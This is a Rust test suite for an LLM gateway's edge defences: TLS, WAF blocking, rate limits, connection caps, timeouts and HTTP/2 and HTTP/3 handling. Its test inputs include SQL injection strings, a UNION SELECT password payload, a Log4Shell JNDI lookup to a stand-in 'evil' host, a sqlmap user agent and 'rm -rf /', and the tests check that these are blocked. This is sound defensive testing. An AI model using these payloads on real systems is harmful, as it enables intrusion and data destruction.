//! Edge protections through real sockets: TLS, WAF, per-IP limits,
//! connection caps, slow-header timeouts, request validation.

use std::net::SocketAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use serde_json::json;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use wafi_auth::keys::{KeyStore, new_key};
use wafi_common::gateway::{GatewayNode, NodeTable, RouteState};
use wafi_core::App;
use wafi_core::config::{Circuit, Config, Edge, Timeouts, Tls};
use wafi_core::ext::Gateway;
use wafi_core::public_router;
use wafi_core::waf::{WafConfig, WafMode};
use wafi_gateway::{Settings, build_parts};
use wafi_mock_llm::{AppState as MockState, Args as MockArgs};

fn repo(path: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join(path)
}

fn waf_config() -> WafConfig {
    WafConfig {
        mode: WafMode::Block,
        rules: vec![
            repo("deploy/gateway/waf/wafi-engine.conf"),
            repo("third_party/coreruleset/crs-setup.conf.example"),
            repo("deploy/gateway/waf/wafi-before-crs.conf"),
            repo("third_party/coreruleset/rules/*.conf"),
        ],
    }
}

fn config(edge: Edge, tls: Option<Tls>, waf: Option<WafConfig>) -> Config {
    Config {
        listen: "127.0.0.1:0".parse().unwrap(),
        tls,
        admin_listen: "127.0.0.1:0".parse().unwrap(),
        admin_token_file: "unused".into(),
        request_log: None,
        trust_loopback_forwarded_for: false,
        max_body_bytes: 64 * 1024,
        timeouts: Timeouts::default(),
        circuit: Circuit::default(),
        edge,
        waf,
        ..Config::default()
    }
}

struct Running {
    addr: SocketAddr,
    secret: String,
    _app: Arc<App>,
    gw: Arc<Gateway>,
}

async fn start(config: Config) -> Running {
    let (entry, secret) = new_key("edge", 10_000, 10_000_000, 64, None);
    let running = build_parts(Settings::new(config, KeyStore::from_entries(vec![entry]))).unwrap();
    let (gw, app) = (running.gateway.clone(), running.gateway.app.clone());
    // One mock backend so allowed requests can complete.
    let args = MockArgs {
        listen: "127.0.0.1:0".parse().unwrap(),
        model: "m".into(),
        api_key_file: None,
        ttft_ms: 5,
        tokens_per_second: 1000,
        default_max_tokens: 2,
        max_running: 16,
        node_id: "n".into(),
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let backend = listener.local_addr().unwrap();
    let mock = wafi_mock_llm::router(MockState::new(args, None));
    tokio::spawn(async move { wafi_http::router::serve(listener, mock).await.unwrap() });
    running
        .llm
        .nodes
        .update(NodeTable {
            version: 1,
            nodes: vec![GatewayNode {
                id: "n".into(),
                region: "r".into(),
                model: "m".into(),
                base_url: format!("http://{backend}"),
                state: RouteState::Ready,
            }],
        })
        .unwrap();
    let listener = std::net::TcpListener::bind(app.config.listen).unwrap();
    listener.set_nonblocking(true).unwrap();
    let addr = listener.local_addr().unwrap();
    // Never stopped: the sender lives for the test.
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    let (serve_app, serve_gw) = (app.clone(), gw.clone());
    tokio::spawn(async move {
        wafi_core::edge::serve_public(
            serve_app.clone(),
            wafi_core::public_service(serve_gw),
            listener,
            wafi_core::edge::tls_config(&serve_app).unwrap(),
            stopped,
        )
        .await
        .unwrap()
    });
    Running {
        addr,
        secret,
        _app: app,
        gw,
    }
}

fn chat_body() -> serde_json::Value {
    json!({"model": "m", "messages": [{"role": "user", "content": "Refactor: SELECT * FROM t WHERE a='1' OR 1=1; <script>x()</script>; rm -rf /"}]})
}

#[tokio::test]
async fn tls_with_certificate_files() {
    let dir = std::env::temp_dir().join(format!("wafi-tls-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    let cert_pem = generated.cert.pem();
    std::fs::write(dir.join("cert.pem"), &cert_pem).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let running = start(config(
        Edge::default(),
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
        }),
        None,
    ))
    .await;
    let client = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(cert_pem.as_bytes()).unwrap())
        .resolve("localhost", running.addr)
        .build()
        .unwrap();
    let url = format!("https://localhost:{}", running.addr.port());
    let resp = client.get(format!("{url}/healthz")).send().await.unwrap();
    assert_eq!(resp.status(), 200);
    assert!(
        resp.headers()["strict-transport-security"]
            .to_str()
            .unwrap()
            .contains("max-age")
    );
    let resp = client
        .post(format!("{url}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 200);
    // Plain HTTP on the TLS port is refused.
    assert!(
        reqwest::get(format!("http://{}/healthz", running.addr))
            .await
            .is_err()
    );
    std::fs::remove_dir_all(dir).unwrap();
}

#[tokio::test]
async fn waf_blocks_attacks_but_not_code_prompts() {
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let http = reqwest::Client::new();
    let base = format!("http://{}", running.addr);
    let resp = http
        .post(format!("{base}/v1/chat/completions"))
        .bearer_auth(&running.secret)
        .json(&chat_body())
        .send()
        .await
        .unwrap();
    assert_eq!(
        resp.status(),
        200,
        "code-heavy prompt must pass: {}",
        resp.text().await.unwrap()
    );

    let blocked = [
        http.get(format!("{base}/v1/models?id=1%27%20OR%20%271%27=%271"))
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("user-agent", "sqlmap/1.7")
            .bearer_auth(&running.secret),
        http.get(format!("{base}/v1/models"))
            .header("x-api-version", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret),
        http.post(format!("{base}/v1/chat/completions"))
            .header("user-agent", "${jndi:ldap://evil/a}")
            .bearer_auth(&running.secret)
            .json(&chat_body()),
    ];
    for request in blocked {
        let resp = request.send().await.unwrap();
        assert_eq!(resp.status(), 403);
        let body: serde_json::Value = resp.json().await.unwrap();
        assert_eq!(body["error"]["code"], "blocked");
    }
}

#[tokio::test]
async fn validation_rejects_malformed_requests() {
    let running = start(config(Edge::default(), None, None)).await;
    let http = reqwest::Client::new();
    let url = format!("http://{}/v1/chat/completions", running.addr);
    let form = http
        .post(&url)
        .bearer_auth(&running.secret)
        .header("content-type", "text/plain")
        .body("x");
    assert_eq!(form.send().await.unwrap().status(), 415);
    let query = http
        .post(format!("{url}?debug=1"))
        .bearer_auth(&running.secret)
        .json(&chat_body());
    assert_eq!(query.send().await.unwrap().status(), 400);
    let mut huge = chat_body();
    huge["max_tokens"] = json!(10_000_000);
    let resp = http
        .post(&url)
        .bearer_auth(&running.secret)
        .json(&huge)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), 400);
    let body: serde_json::Value = resp.json().await.unwrap();
    assert!(
        body["error"]["message"]
            .as_str()
            .unwrap()
            .contains("max_tokens")
    );
}

#[tokio::test]
async fn per_ip_request_budget() {
    let edge = Edge {
        requests_per_minute_per_ip: 3,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let url = format!("http://{}/healthz", running.addr);
    for _ in 0..3 {
        assert_eq!(reqwest::get(&url).await.unwrap().status(), 200);
    }
    let resp = reqwest::get(&url).await.unwrap();
    assert_eq!(resp.status(), 429);
    assert!(resp.headers().contains_key("retry-after"));
}

#[tokio::test]
async fn per_ip_connection_cap() {
    let edge = Edge {
        max_connections_per_ip: 2,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let _a = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let _b = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    tokio::time::sleep(Duration::from_millis(100)).await;
    let mut c = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    c.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n\r\n")
        .await
        .ok();
    let mut buf = [0u8; 64];
    let read = tokio::time::timeout(Duration::from_secs(2), c.read(&mut buf))
        .await
        .unwrap();
    assert!(
        matches!(read, Ok(0) | Err(_)),
        "third connection should be closed"
    );
}

#[tokio::test]
async fn slow_headers_are_cut_off() {
    let edge = Edge {
        header_read_timeout_ms: 300,
        ..Edge::default()
    };
    let running = start(config(edge, None, None)).await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /healthz HTTP/1.1\r\nhost: x\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 256];
    let started = std::time::Instant::now();
    let read = tokio::time::timeout(Duration::from_secs(3), conn.read(&mut buf))
        .await
        .expect("server must close");
    assert!(started.elapsed() < Duration::from_secs(2));
    // hyper may answer 408 before closing; either way no request is served.
    let text = String::from_utf8_lossy(&buf[..read.unwrap_or(0)]).to_string();
    assert!(!text.contains("200 OK"), "{text}");
}

#[tokio::test]
async fn http2_clients_pass_the_waf() {
    // HTTP/2 carries the host in :authority, not a Host header; the WAF must
    // not mistake that for a host-less (suspicious) request.
    let running = start(config(Edge::default(), None, Some(waf_config()))).await;
    let stream = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let (mut sender, connection) = hyper::client::conn::http2::handshake(
        hyper_util::rt::TokioExecutor::new(),
        hyper_util::rt::TokioIo::new(stream),
    )
    .await
    .unwrap();
    tokio::spawn(connection);
    let request = |ua: &str| {
        hyper::Request::builder()
            .uri("http://llm.test/healthz")
            .header("user-agent", ua)
            .header("accept", "*/*")
            .body(http_body_util::Empty::<bytes::Bytes>::new())
            .unwrap()
    };
    let ok = sender.send_request(request("curl/8.5.0")).await.unwrap();
    assert_eq!(ok.version(), hyper::Version::HTTP_2);
    assert_eq!(ok.status(), 200);
    let attack = sender.send_request(request("sqlmap/1.7")).await.unwrap();
    assert_eq!(
        attack.status(),
        403,
        "attacks over HTTP/2 are still blocked"
    );
}

/// An upstream with an endless download and a WebSocket echo.
async fn slot_upstream() -> SocketAddr {
    let endless = || async {
        let chunk = bytes::Bytes::from(vec![b'x'; 64 * 1024]);
        let stream =
            futures_util::stream::repeat_with(move || Ok::<_, std::io::Error>(chunk.clone()));
        wafi_http::Body::from_stream(stream)
    };
    let ws = |mut req: wafi_http::router::Request| async move {
        use futures_util::{SinkExt, StreamExt};
        use tokio_tungstenite::tungstenite::{
            Message, handshake::derive_accept_key, protocol::Role,
        };
        let key = req
            .headers()
            .get("sec-websocket-key")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_owned();
        let accept = derive_accept_key(key.as_bytes());
        let on_upgrade = req
            .extensions_mut()
            .remove::<wafi_http::h1::server::OnUpgrade>();
        tokio::spawn(async move {
            let Some(u) = on_upgrade else { return };
            let Ok(io) = u.upgraded().await else { return };
            let mut socket =
                tokio_tungstenite::WebSocketStream::from_raw_socket(io, Role::Server, None).await;
            while let Some(Ok(msg)) = socket.next().await {
                if let Message::Text(t) = msg {
                    let _ = socket.send(Message::Text(t)).await;
                }
            }
        });
        http::Response::builder()
            .status(http::StatusCode::SWITCHING_PROTOCOLS)
            .header(http::header::CONNECTION, "upgrade")
            .header(http::header::UPGRADE, "websocket")
            .header("sec-websocket-accept", accept)
            .body(wafi_http::Body::empty())
            .unwrap()
    };
    let router = wafi_http::router::Router::new()
        .route("/endless", wafi_http::router::get(endless))
        .route("/ws", wafi_http::router::get(ws));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move { wafi_http::router::serve(listener, router).await.unwrap() });
    addr
}

/// A proxy site for app.test, with short slot-holding limits.
async fn start_slots() -> Running {
    let edge = Edge {
        idle_timeout_ms: 500,
        send_timeout_ms: 500,
        websocket_idle_timeout_ms: 1_500,
        ..Edge::default()
    };
    let upstream = slot_upstream().await;
    start(Config {
        sites: vec![wafi_core::config::Site {
            hosts: vec!["app.test".into()],
            kind: wafi_core::config::SiteKind::proxy(),
            upstreams: vec![format!("http://{upstream}")],
            routes: vec![],
            waf: None,
            max_body_bytes: None,
            ..Default::default()
        }],
        ..config(edge, None, None)
    })
    .await
}

/// Read until the server closes; `None` if it is still sending after
/// `limit`.
async fn read_to_close(conn: &mut tokio::net::TcpStream, limit: Duration) -> Option<usize> {
    let mut total = 0;
    let mut buf = vec![0u8; 256 * 1024];
    let deadline = tokio::time::Instant::now() + limit;
    loop {
        match tokio::time::timeout_at(deadline, conn.read(&mut buf)).await {
            Err(_) => return None,
            Ok(Ok(0)) | Ok(Err(_)) => return Some(total),
            Ok(Ok(n)) => total += n,
        }
    }
}

#[tokio::test]
async fn idle_http2_connections_are_closed() {
    // HTTP/2 clients answer the server's PINGs, so without an idle limit a
    // connection with no requests holds its slot forever.
    let running = start_slots().await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n\x00\x00\x00\x04\x00\x00\x00\x00\x00")
        .await
        .unwrap();
    let started = std::time::Instant::now();
    assert!(
        read_to_close(&mut conn, Duration::from_secs(5))
            .await
            .is_some(),
        "idle connection kept"
    );
    assert!(
        started.elapsed() >= Duration::from_millis(400),
        "closed before the idle limit"
    );
}

#[tokio::test]
async fn clients_that_stop_reading_are_cut_off() {
    let running = start_slots().await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /endless HTTP/1.1\r\nHost: app.test\r\n\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 1024];
    assert!(conn.read(&mut buf).await.unwrap() > 0);
    // Stop reading: the gateway's writes back up, then it gives up.
    tokio::time::sleep(Duration::from_secs(4)).await;
    assert!(
        read_to_close(&mut conn, Duration::from_secs(5))
            .await
            .is_some(),
        "the endless download was still flowing"
    );
}

#[tokio::test]
async fn websockets_live_while_they_talk() {
    use futures_util::{SinkExt, StreamExt};
    use tokio_tungstenite::tungstenite::Message;
    let running = start_slots().await;
    let mut request =
        tokio_tungstenite::tungstenite::client::IntoClientRequest::into_client_request(format!(
            "ws://{}/ws",
            running.addr
        ))
        .unwrap();
    request
        .headers_mut()
        .insert("host", "app.test".parse().unwrap());
    let (mut ws, response) = tokio_tungstenite::connect_async(request).await.unwrap();
    assert_eq!(response.status(), 101);
    // Messages every 400 ms for 3 s: past the request idle limit (0.5 s) and
    // the WebSocket one (1.5 s) in total, but never silent that long.
    for i in 0..8 {
        ws.send(Message::Text(format!("m{i}").into()))
            .await
            .unwrap();
        let reply = ws.next().await.unwrap().unwrap();
        assert_eq!(reply.into_text().unwrap().as_str(), format!("m{i}"));
        tokio::time::sleep(Duration::from_millis(400)).await;
    }
    // Silent past the WebSocket limit: closed.
    let closed = tokio::time::timeout(Duration::from_secs(5), ws.next()).await;
    assert!(
        matches!(
            closed,
            Ok(None) | Ok(Some(Err(_))) | Ok(Some(Ok(Message::Close(_))))
        ),
        "{closed:?}"
    );
}

#[tokio::test]
async fn banned_clients_are_refused_before_any_handshake() {
    let running = start(config(Edge::default(), None, None)).await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    conn.write_all(b"GET /healthz HTTP/1.1\r\nHost: x\r\n\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 256];
    assert!(
        conn.read(&mut buf).await.unwrap() > 0,
        "served before the ban"
    );
    running
        ._app
        .security
        .state
        .ban("127.0.0.1".parse().unwrap(), 60, "test")
        .await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let _ = conn
        .write_all(b"GET /healthz HTTP/1.1\r\nHost: x\r\n\r\n")
        .await;
    let read = tokio::time::timeout(Duration::from_secs(2), conn.read(&mut buf))
        .await
        .unwrap();
    assert!(matches!(read, Ok(0) | Err(_)), "banned client got {read:?}");
}

/// An HTTP/3 client trusting `cert`.
async fn h3_client(
    cert: rustls::pki_types::CertificateDer<'static>,
    server: SocketAddr,
) -> Result<h3::client::SendRequest<h3_quinn::OpenStreams, bytes::Bytes>, String> {
    let mut roots = rustls::RootCertStore::empty();
    roots.add(cert).unwrap();
    let mut crypto = rustls::ClientConfig::builder_with_provider(Arc::new(
        rustls::crypto::aws_lc_rs::default_provider(),
    ))
    .with_safe_default_protocol_versions()
    .unwrap()
    .with_root_certificates(roots)
    .with_no_client_auth();
    crypto.alpn_protocols = vec![b"h3".to_vec()];
    let quic = quinn::crypto::rustls::QuicClientConfig::try_from(crypto).unwrap();
    let mut endpoint = quinn::Endpoint::client("127.0.0.1:0".parse().unwrap()).unwrap();
    endpoint.set_default_client_config(quinn::ClientConfig::new(Arc::new(quic)));
    let conn = tokio::time::timeout(
        Duration::from_secs(5),
        endpoint.connect(server, "localhost").unwrap(),
    )
    .await
    .map_err(|_| "handshake timed out".to_string())?
    .map_err(|e| e.to_string())?;
    let (mut driver, send) = h3::client::new(h3_quinn::Connection::new(conn))
        .await
        .map_err(|e| e.to_string())?;
    tokio::spawn(async move {
        let _ = std::future::poll_fn(|cx| driver.poll_close(cx)).await;
        drop(endpoint);
    });
    Ok(send)
}

async fn h3_request(
    send: &mut h3::client::SendRequest<h3_quinn::OpenStreams, bytes::Bytes>,
    request: http::Request<()>,
    body: Option<&str>,
) -> (u16, http::HeaderMap, String) {
    use bytes::Buf;
    let mut stream = send.send_request(request).await.unwrap();
    if let Some(body) = body {
        stream
            .send_data(bytes::Bytes::from(body.to_string()))
            .await
            .unwrap();
    }
    stream.finish().await.unwrap();
    let response = stream.recv_response().await.unwrap();
    let mut text = Vec::new();
    while let Some(mut chunk) = stream.recv_data().await.unwrap() {
        text.extend_from_slice(&chunk.copy_to_bytes(chunk.remaining()));
    }
    (
        response.status().as_u16(),
        response.headers().clone(),
        String::from_utf8_lossy(&text).into(),
    )
}

#[tokio::test]
async fn http3_serves_the_same_router() {
    let dir = std::env::temp_dir().join(format!("wafi-h3-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let generated = rcgen::generate_simple_self_signed(vec!["localhost".to_string()]).unwrap();
    let cert_pem = generated.cert.pem();
    std::fs::write(dir.join("cert.pem"), &cert_pem).unwrap();
    std::fs::write(dir.join("key.pem"), generated.signing_key.serialize_pem()).unwrap();
    let mut cfg = config(
        Edge {
            idle_timeout_ms: 1_500,
            ..Edge::default()
        },
        Some(Tls::Files {
            cert_file: dir.join("cert.pem"),
            key_file: dir.join("key.pem"),
        }),
        Some(waf_config()),
    );
    cfg.http3 = true;
    let running = start(cfg).await;
    let app = running._app.clone();
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let udp = socket.local_addr().unwrap();
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    let tls = wafi_core::edge::tls_config(&app).unwrap().unwrap();
    tokio::spawn(wafi_core::http3::serve(
        app.clone(),
        public_router(running.gw.clone()),
        socket,
        tls.config,
        stopped,
    ));

    // TCP responses advertise HTTP/3.
    let tcp = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(cert_pem.as_bytes()).unwrap())
        .resolve("localhost", running.addr)
        .build()
        .unwrap();
    let resp = tcp
        .get(format!("https://localhost:{}/healthz", running.addr.port()))
        .send()
        .await
        .unwrap();
    assert!(
        resp.headers()["alt-svc"]
            .to_str()
            .unwrap()
            .starts_with("h3=")
    );

    let cert = generated.cert.der().clone();
    let mut h3 = h3_client(cert.clone(), udp).await.unwrap();
    let base = format!("https://localhost:{}", udp.port());
    let get = |path: &str| {
        http::Request::get(format!("{base}{path}"))
            .body(())
            .unwrap()
    };
    let (status, headers, body) = h3_request(&mut h3, get("/healthz"), None).await;
    assert_eq!((status, body.as_str()), (200, "ok"));
    assert!(headers.contains_key("strict-transport-security"));
    // A request body through the LLM API.
    let chat = http::Request::post(format!("{base}/v1/chat/completions"))
        .header("authorization", format!("Bearer {}", running.secret))
        .header("content-type", "application/json")
        .body(())
        .unwrap();
    let (status, _, body) = h3_request(&mut h3, chat, Some(&chat_body().to_string())).await;
    assert_eq!(status, 200, "{body}");
    assert!(body.contains("choices"));
    // The WAF applies over HTTP/3 too (to authenticated callers: the LLM
    // API refuses others first, as over TCP).
    let attack =
        "/v1/models?id=1%27%20OR%20%271%27%3D%271%20UNION%20SELECT%20password%20FROM%20users--";
    let over_tcp = tcp
        .get(format!("https://localhost:{}{attack}", running.addr.port()))
        .bearer_auth(&running.secret)
        .send()
        .await
        .unwrap()
        .status();
    let signed = |path: &str| {
        http::Request::get(format!("{base}{path}"))
            .header("authorization", format!("Bearer {}", running.secret))
            .body(())
            .unwrap()
    };
    let (status, _, _) = h3_request(&mut h3, signed(attack), None).await;
    assert_eq!((over_tcp.as_u16(), status), (403, 403));
    let (status, _, _) = h3_request(&mut h3, get(attack), None).await;
    assert_eq!(status, 401, "unauthenticated: refused before the WAF");

    // An idle connection is closed (QUIC PINGs do not keep it).
    tokio::time::sleep(Duration::from_millis(3_500)).await;
    let mut stream = h3.send_request(get("/healthz")).await;
    if let Ok(stream) = stream.as_mut() {
        assert!(
            stream.finish().await.is_err() || stream.recv_response().await.is_err(),
            "idle HTTP/3 connection kept"
        );
    }

    // A banned client gets no QUIC handshake.
    app.security
        .state
        .ban("127.0.0.1".parse().unwrap(), 60, "test")
        .await;
    assert!(
        h3_client(cert, udp).await.is_err(),
        "banned client got a connection"
    );
    std::fs::remove_dir_all(dir).unwrap();
}
